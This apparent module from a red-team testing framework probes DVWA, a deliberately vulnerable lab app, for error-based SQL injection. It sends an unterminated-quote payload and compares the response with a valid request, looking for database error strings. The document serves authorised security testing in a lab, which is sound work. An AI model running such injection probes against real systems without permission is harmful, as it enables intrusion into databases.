"""Error-based SQL injection on DVWA's own SQL Injection page (standalone addition; not wired
into the planner's registry -- `red/planner/actions.py` is untouched by this file).

A different lab target and a different database than `sqli_blind.py`'s Juice Shop login: DVWA's
`/vulnerabilities/sqli/?id=` runs on MariaDB, and this page's query is built by wrapping the
raw `id` value in single quotes server-side, so a lone `'` breaks the query and MariaDB's own
syntax-error text comes back in the page body. Confirmed by hand before writing this module:

    curl ".../vulnerabilities/sqli/?id=1'&Submit=Submit"  (logged in, security=low)
    -> "You have an error in your SQL syntax; check the manual that corresponds to your
        MariaDB server version ... near ''1''' at line 1"

Same oracle, same shape as `sqli_blind.judge_login_error_based`: `BooleanDiffOracle` diffs a
broken request against a valid-looking one on a "does the body mention a DB error" signal.
`_DB_ERROR_MARKERS` is a deliberate copy of `sqli_blind.py`'s own private list, not an import of
it, so the two engines stay independent of each other's internals -- the same choice
`sqli_generic.py` made and documented for the same reason. (It already includes "you have an
error in your sql syntax", so no marker needed to be added for this target.)

Needs a logged-in DVWA session with security set to "low" first -- see `dvwa_auth.py`. `run()`
takes an already-authenticated `http` rather than logging in itself, so a caller (or a test)
controls that lifecycle explicitly; `run()`'s own default `base_url` is DVWA's internal lab
address, the only one it has (no host port is published for DVWA -- see
`docs/evidence/red/2026-12-24_unseen-target-dvwa.md`).
"""

from red.adapters.http import HttpResult, HttpTool
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.boolean_diff import BooleanDiffOracle

DVWA_INTERNAL = "http://172.30.0.60"
SQLI_PATH = "/vulnerabilities/sqli/"
ERROR_PAYLOAD = "1'"  # unterminated quote
VALID_PAYLOAD = "1"

# Deliberately duplicated from sqli_blind.py's own private list (see module docstring).
_DB_ERROR_MARKERS = (
    "sqlite_error", "sqlitedatabaseerror", "sequelizedatabaseerror", "syntax error",
    "ora-00933", "you have an error in your sql syntax", "unterminated quoted string",
)


def _has_db_error(result: HttpResult) -> object:
    text = result.text.lower()
    return any(marker in text for marker in _DB_ERROR_MARKERS)


def _request(http: HttpTool, base_url: str, id_value: str) -> HttpResult:
    return http.request("GET", base_url.rstrip("/") + SQLI_PATH, params={"id": id_value, "Submit": "Submit"})


def judge(broken_result: HttpResult, valid_result: HttpResult) -> tuple:
    """Pure decision: a test can drive it with fixed responses, no network."""
    return BooleanDiffOracle(
        broken_result, valid_result, signal=_has_db_error,
        requests=[
            {"method": "GET", "path": SQLI_PATH, "note": f"id={ERROR_PAYLOAD}"},
            {"method": "GET", "path": SQLI_PATH, "note": f"id={VALID_PAYLOAD}"},
        ],
    ).judge()


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Error-based SQL injection in the id parameter",
        cwe_id="CWE-89",
        stride_category="Tampering",
        mitre_technique_id="T1190",
        target=url,
        severity="critical",
    )


def run(http: HttpTool, *, base_url: str = DVWA_INTERNAL) -> VerifiedFinding | None:
    """Live attempt against an already-authenticated session (see the module docstring)."""
    url = base_url.rstrip("/") + SQLI_PATH
    broken_result = _request(http, base_url, ERROR_PAYLOAD)
    valid_result = _request(http, base_url, VALID_PAYLOAD)
    verdict, proof = judge(broken_result, valid_result)
    return keep(_candidate(url), verdict, proof)
